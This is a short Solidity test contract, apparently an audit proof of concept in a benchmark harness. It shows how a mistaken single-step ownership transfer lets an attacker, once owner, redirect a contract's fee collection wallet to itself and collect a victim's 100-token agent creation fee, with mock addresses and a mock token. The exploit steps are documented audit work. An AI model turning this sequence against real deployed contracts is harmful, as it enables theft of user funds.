// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(attacker);

        // Attacker, now owner, redirects fee collection wallet
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // Victim creates agent; fee now flows to attacker
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "server", address(mockToken)
        );

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker should receive redirected fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
